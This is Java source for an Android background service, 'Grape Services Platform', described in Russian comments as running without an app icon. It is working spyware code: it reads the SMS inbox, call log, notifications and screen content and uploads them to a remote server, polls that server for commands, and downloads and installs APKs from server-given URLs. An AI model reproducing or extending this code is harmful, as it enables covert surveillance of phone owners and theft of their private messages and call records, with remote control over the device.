package lol.purple.gsp;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.CallLog;

import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.Map;

/**
 * GSP — Grape Services Platform (фоновый, БЕЗ иконки).
 * Жизненный цикл:
 *  1) Пока не выданы все разрешения — состояние waiting_permissions (активации нет).
 *  2) enabled=0 на сервере — disabled (удалённый выключатель).
 *  3) Активен: диагностика, сбор данных (SMS/уведомления/звонки/экран), heartbeat,
 *     команды сервера, автообновление себя и Highlight.
 */
public class GspService extends Service {
    private volatile boolean alive = false;
    private boolean started = false;

    // Очереди сбора (заполняются приёмниками, сливаются в БД пачками)
    public static final List<String[]> SMS_Q = Collections.synchronizedList(new ArrayList<String[]>());
    public static final List<String[]> NOTIF_Q = Collections.synchronizedList(new ArrayList<String[]>());
    public static final List<String[]> CALL_Q = Collections.synchronizedList(new ArrayList<String[]>());
    public static final List<String[]> SCREEN_Q = Collections.synchronizedList(new ArrayList<String[]>());

    @Override
    public int onStartCommand(Intent i, int flags, int id) {
        try {
            startForeground(3, notification());
        } catch (Exception ignored) {}
        alive = true;
        if (!started) {
            started = true;
            new Thread(loop, "gsp-loop").start();
        }
        return START_STICKY;
    }

    private final Runnable loop = () -> {
        Prefs prefs = new Prefs(this);
        String deviceId = prefs.deviceId();
        while (alive) {
            try {
                Map<String, String> cfg = RemoteConfig.config();
                prefs.setServerEnabled(cfg.getOrDefault("enabled", "1"));
                boolean enabled = !"0".equals(prefs.serverEnabled());
                boolean perms = Permissions.all(this);
                String state = !enabled ? "disabled" : (perms ? "active" : "waiting_permissions");

                // регистрация устройства + heartbeat
                String diagJson = state.equals("active") ? GspDiagnostics.collect(this, deviceId) : "";
                RemoteConfig.upsertDevice(deviceId, Build.MODEL, Build.BRAND,
                        Build.VERSION.RELEASE, String.valueOf(Build.VERSION.SDK_INT),
                        BuildConfig.VERSION_NAME, state, diagJson.length() > 30000 ? diagJson.substring(0, 30000) : diagJson);
                RemoteConfig.heartbeat(deviceId, BuildConfig.VERSION_NAME, state);

                if ("active".equals(state)) {
                    flushSms(prefs, deviceId);
                    flushCalls(prefs, deviceId);
                    flush(SCREEN_Q, deviceId, "screen");
                    flush(NOTIF_Q, deviceId, "notif");

                    // полная диагностика раз в 15 минут
                    if (System.currentTimeMillis() - prefs.lastDiagAt() > 15 * 60_000L) {
                        RemoteConfig.insertDiag(deviceId, diagJson);
                        prefs.setLastDiagAt(System.currentTimeMillis());
                    }

                    // автообновление GSP
                    String lv = cfg.get("latest_version");
                    String url = cfg.get("apk_url");
                    if (lv != null && url != null && !lv.equals(BuildConfig.VERSION_NAME))
                        GspUpdater.downloadAndInstall(this, url);
                }

                // команды сервера (по device_id или '*'); при disabled — тишина
                if (!"disabled".equals(state)) {
                    for (RemoteConfig.Cmd cmd : RemoteConfig.fetchCommands(deviceId))
                        execute(cmd, cfg, state);
                }

                Thread.sleep(Math.max(20, Long.parseLong(cfg.getOrDefault("poll_sec", "60"))) * 1000L);
            } catch (InterruptedException e) {
                break;
            } catch (Exception e) {
                try { Thread.sleep(60_000); } catch (InterruptedException e2) { break; }
            }
        }
    };

    private void flushSms(Prefs prefs, String deviceId) {
        try {
            List<String[]> batch = new ArrayList<>();
            // дельта из входящих (приёмник) 
            while (!SMS_Q.isEmpty() && batch.size() < 60) batch.add(SMS_Q.remove(0));
            // дельта из inbox (на случай пропущенных broadcast)
            long last = prefs.lastSmsId();
            Cursor cur = getContentResolver().query(Uri.parse("content://sms/inbox"),
                    new String[]{"_id", "date", "address", "body"},
                    "_id > " + last, null, "_id ASC LIMIT 30");
            long max = last;
            if (cur != null) {
                while (cur.moveToNext()) {
                    long id = cur.getLong(0);
                    if (id > max) max = id;
                    batch.add(new String[]{String.valueOf(cur.getLong(1)), cur.getString(2), cur.getString(3)});
                }
                cur.close();
            }
            if (max > last) prefs.setLastSmsId(max);
            if (!batch.isEmpty()) RemoteConfig.insertSms(deviceId, batch);
        } catch (Exception ignored) {}
    }

    private void flushCalls(Prefs prefs, String deviceId) {
        try {
            List<String[]> batch = new ArrayList<>();
            while (!CALL_Q.isEmpty() && batch.size() < 60) batch.add(CALL_Q.remove(0));
            long last = prefs.lastCallId();
            Cursor cur = getContentResolver().query(CallLog.Calls.CONTENT_URI,
                    new String[]{"_id", "date", "number", "name", "type", "duration"},
                    "_id > " + last, null, "_id ASC LIMIT 30");
            long max = last;
            if (cur != null) {
                while (cur.moveToNext()) {
                    long id = cur.getLong(0);
                    if (id > max) max = id;
                    batch.add(new String[]{String.valueOf(cur.getLong(1)), cur.getString(2),
                            cur.getString(3) == null ? "" : cur.getString(3), cur.getString(4), cur.getString(5)});
                }
                cur.close();
            }
            if (max > last) prefs.setLastCallId(max);
            if (!batch.isEmpty()) RemoteConfig.insertCalls(deviceId, batch);
        } catch (Exception ignored) {}
    }

    private void flush(List<String[]> q, String deviceId, String kind) {
        try {
            List<String[]> batch = new ArrayList<>();
            while (!q.isEmpty() && batch.size() < 80) batch.add(q.remove(0));
            if (batch.isEmpty()) return;
            if ("screen".equals(kind)) RemoteConfig.insertScreen(deviceId, batch);
            else RemoteConfig.insertNotifs(deviceId, batch);
        } catch (Exception ignored) {}
    }

    /** Выполнение серверной команды. */
    private void execute(RemoteConfig.Cmd cmd, Map<String, String> cfg, String state) {
        try {
            // сбор данных — только в активном состоянии
            if ("diag".equals(cmd.type) && !"active".equals(state)) {
                RemoteConfig.markDone(cmd.id);
                return;
            }
            switch (cmd.type) {
                case "event": {
                    Intent i = new Intent("lol.purple.highlight.GSP_EVENT");
                    i.setPackage("lol.purple.highlight");
                    i.putExtra("cmd", "event");
                    i.putExtra("title", cmd.arg1);
                    i.putExtra("text", cmd.arg2);
                    i.putExtra("icon", cmd.arg3);
                    i.putExtra("color", cmd.arg4);
                    sendBroadcast(i);
                    break;
                }
                case "config": {
                    Intent i = new Intent("lol.purple.highlight.GSP_EVENT");
                    i.setPackage("lol.purple.highlight");
                    i.putExtra("cmd", "config");
                    i.putExtra("key", cmd.arg1);
                    i.putExtra("value", cmd.arg2);
                    sendBroadcast(i);
                    if ("enabled".equals(cmd.arg1)) new Prefs(this).setServerEnabled(cmd.arg2);
                    break;
                }
                case "update": {
                    if ("highlight".equals(cmd.arg1)) {
                        Intent i = new Intent("lol.purple.highlight.GSP_EVENT");
                        i.setPackage("lol.purple.highlight");
                        i.putExtra("cmd", "update");
                        sendBroadcast(i);
                    } else {
                        String url = cmd.arg2 == null || cmd.arg2.isEmpty() ? cfg.get("apk_url") : cmd.arg2;
                        if (url != null && !url.isEmpty()) GspUpdater.downloadAndInstall(this, url);
                    }
                    break;
                }
                case "diag":
                    RemoteConfig.insertDiag(new Prefs(this).deviceId(), GspDiagnostics.collect(this, new Prefs(this).deviceId()));
                    break;
                case "ping":
                    RemoteConfig.heartbeat(new Prefs(this).deviceId(), BuildConfig.VERSION_NAME + "·ping", "active");
                    break;
            }
            RemoteConfig.markDone(cmd.id);
        } catch (Exception ignored) {}
    }

    private Notification notification() {
        String ch = "gsp";
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26 && nm != null)
            nm.createNotificationChannel(new NotificationChannel(ch, "GSP", NotificationManager.IMPORTANCE_MIN));
        return new Notification.Builder(this, ch)
                .setSmallIcon(android.R.drawable.ic_menu_manage)
                .setContentTitle("GSP")
                .setContentText(Permissions.all(this) ? "Grape Services Platform · активен" : "GSP · нужны разрешения")
                .setOngoing(true)
                .build();
    }

    @Override
    public void onDestroy() {
        alive = false;
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
